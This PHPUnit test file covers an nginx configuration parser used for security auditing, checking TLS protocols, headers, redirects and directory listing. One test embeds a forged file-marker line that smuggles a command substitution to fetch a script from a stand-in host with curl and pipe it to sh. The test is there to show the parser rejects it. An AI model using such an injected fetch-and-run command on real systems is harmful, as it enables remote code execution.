<?php

namespace Tests\Unit\Services\ConfigAudit;

use App\Services\ConfigAudit\Parsers\NginxConfigParser;
use PHPUnit\Framework\TestCase;

class NginxConfigParserTest extends TestCase
{
    protected const DUMP = <<<'NGINX'
nginx: the configuration file /etc/nginx/nginx.conf syntax is ok
nginx: configuration file /etc/nginx/nginx.conf test is successful
# configuration file /etc/nginx/nginx.conf:
user www-data;
worker_processes auto;
events {
    worker_connections 768;
}
http {
    # gzip on;
    server_tokens off;
    ssl_protocols TLSv1 TLSv1.1 TLSv1.2 TLSv1.3;
    add_header X-Frame-Options SAMEORIGIN;
    include /etc/nginx/conf.d/*.conf;
    include /etc/nginx/sites-enabled/*;
}

# configuration file /etc/nginx/sites-enabled/shop:
server {
    listen 80;
    server_name shop.example.com;
    if ($host = shop.example.com) {
        return 301 https://$host$request_uri;
    }
}
server {
    listen 443 ssl http2;
    server_name shop.example.com www.shop.example.com;
    ssl_certificate /etc/letsencrypt/live/shop.example.com/fullchain.pem;
    ssl_protocols TLSv1.2 TLSv1.3;
    add_header Strict-Transport-Security "max-age=31536000" always;
    location ~ /\.(?!well-known).* { deny all; }
    location /files/ { autoindex on; }
}

# configuration file /etc/nginx/sites-enabled/blog:
server {
    listen 80;
    server_name blog.example.com;
    root "/var/www/blog";
}
NGINX;

    /**
     * @param  array<string, mixed>  $parsed
     * @return array<string, mixed>
     */
    protected function vhost(array $parsed, string $name, int $port): array
    {
        foreach ($parsed['vhosts'] as $vhost) {
            if (in_array($name, $vhost['names'], true) && in_array($port, $vhost['ports'], true)) {
                return $vhost;
            }
        }
        $this->fail("No vhost {$name}:{$port} parsed.");
    }

    public function test_reads_effective_global_settings_ignoring_comments(): void
    {
        $parsed = (new NginxConfigParser)->parse(self::DUMP, '1.24.0');

        $this->assertTrue($parsed['full_config_read']);
        $this->assertSame('auto', $parsed['worker_processes']);
        $this->assertSame(768, $parsed['worker_connections']);
        $this->assertFalse($parsed['gzip_enabled'], 'A commented "# gzip on;" must not count as enabled.');
        $this->assertSame('off', $parsed['server_tokens']);
    }

    public function test_follows_include_globs_into_every_server_block(): void
    {
        $parsed = (new NginxConfigParser)->parse(self::DUMP, '1.24.0');

        $this->assertCount(3, $parsed['vhosts']);
        $this->assertSame('/etc/nginx/sites-enabled/blog', $this->vhost($parsed, 'blog.example.com', 80)['file']);
    }

    public function test_describes_tls_server_block(): void
    {
        $shop = $this->vhost((new NginxConfigParser)->parse(self::DUMP, '1.24.0'), 'shop.example.com', 443);

        $this->assertTrue($shop['ssl']);
        $this->assertTrue($shop['http2']);
        $this->assertSame([], $shop['weak_tls_protocols']);
        $this->assertSame(['/etc/letsencrypt/live/shop.example.com/fullchain.pem'], $shop['certificates']);
        $this->assertTrue($shop['denies_hidden_files']);
    }

    public function test_flags_reverse_proxy_only_server_blocks(): void
    {
        $dump = <<<'NGINX'
# configuration file /etc/nginx/nginx.conf:
http {
    server {
        listen 80;
        server_name api.example.com;
        location / { proxy_pass http://127.0.0.1:3000; }
    }
    server {
        listen 8080;
        server_name app.example.com;
        root /var/www/app;
        location / { proxy_pass http://127.0.0.1:3000; }
    }
}
NGINX;
        $parsed = (new NginxConfigParser)->parse($dump, '1.24.0');

        $this->assertTrue($this->vhost($parsed, 'api.example.com', 80)['proxy_only']);
        $this->assertFalse($this->vhost($parsed, 'app.example.com', 8080)['proxy_only']);
    }

    public function test_server_add_header_replaces_inherited_http_headers(): void
    {
        $parsed = (new NginxConfigParser)->parse(self::DUMP, '1.24.0');

        $this->assertSame(['strict-transport-security'], $this->vhost($parsed, 'shop.example.com', 443)['headers']);
        $this->assertSame(['x-frame-options'], $this->vhost($parsed, 'blog.example.com', 80)['headers']);
    }

    public function test_detects_https_redirect_inside_if_block(): void
    {
        $parsed = (new NginxConfigParser)->parse(self::DUMP, '1.24.0');

        $this->assertTrue($this->vhost($parsed, 'shop.example.com', 80)['redirects_to_https']);
        $this->assertFalse($this->vhost($parsed, 'blog.example.com', 80)['redirects_to_https']);
    }

    public function test_reports_where_directory_listing_is_enabled(): void
    {
        $parsed = (new NginxConfigParser)->parse(self::DUMP, '1.24.0');

        $this->assertCount(1, $parsed['directory_listing']);
        $this->assertStringStartsWith('/etc/nginx/sites-enabled/shop (', $parsed['directory_listing'][0]);
    }

    public function test_http_level_protocols_apply_when_server_sets_none(): void
    {
        $dump = "# configuration file /etc/nginx/nginx.conf:\nhttp { ssl_protocols TLSv1 TLSv1.2; server { listen 443 ssl; server_name a.test; } }\n";

        $vhost = (new NginxConfigParser)->parse($dump, '1.24.0')['vhosts'][0];

        $this->assertSame(['TLSv1'], $vhost['weak_tls_protocols']);
        $this->assertTrue($vhost['tls_protocols_explicit']);
    }

    public function test_default_protocols_depend_on_nginx_version(): void
    {
        $dump = "# configuration file /etc/nginx/nginx.conf:\nhttp { server { listen 443 ssl; server_name a.test; } }\n";

        $old = (new NginxConfigParser)->parse($dump, '1.18.0')['vhosts'][0];
        $new = (new NginxConfigParser)->parse($dump, '1.24.0')['vhosts'][0];

        $this->assertSame(['TLSv1', 'TLSv1.1'], $old['weak_tls_protocols']);
        $this->assertFalse($old['tls_protocols_explicit']);
        $this->assertSame([], $new['weak_tls_protocols']);
    }

    public function test_forged_file_marker_with_shell_syntax_is_not_taken_as_a_file(): void
    {
        $dump = <<<'NGINX'
# configuration file /etc/nginx/nginx.conf:
http { include /etc/nginx/sites-enabled/*; }

# configuration file /etc/nginx/sites-enabled/a:
# configuration file /etc/nginx/sites-enabled/a$(curl${IFS}evil.example|sh):
server { listen 80; server_name a.example.com; location / { autoindex on; } }
NGINX;

        $parsed = (new NginxConfigParser)->parse($dump, '1.24.0');

        $this->assertSame('/etc/nginx/sites-enabled/a', $this->vhost($parsed, 'a.example.com', 80)['file']);
        $this->assertStringStartsWith('/etc/nginx/sites-enabled/a (', $parsed['directory_listing'][0]);
    }

    public function test_output_without_dump_markers_is_unreadable(): void
    {
        $output = 'nginx: [emerg] cannot load certificate key "/etc/ssl/private/key.pem": Permission denied';

        $this->assertNull((new NginxConfigParser)->parse($output));
    }
}
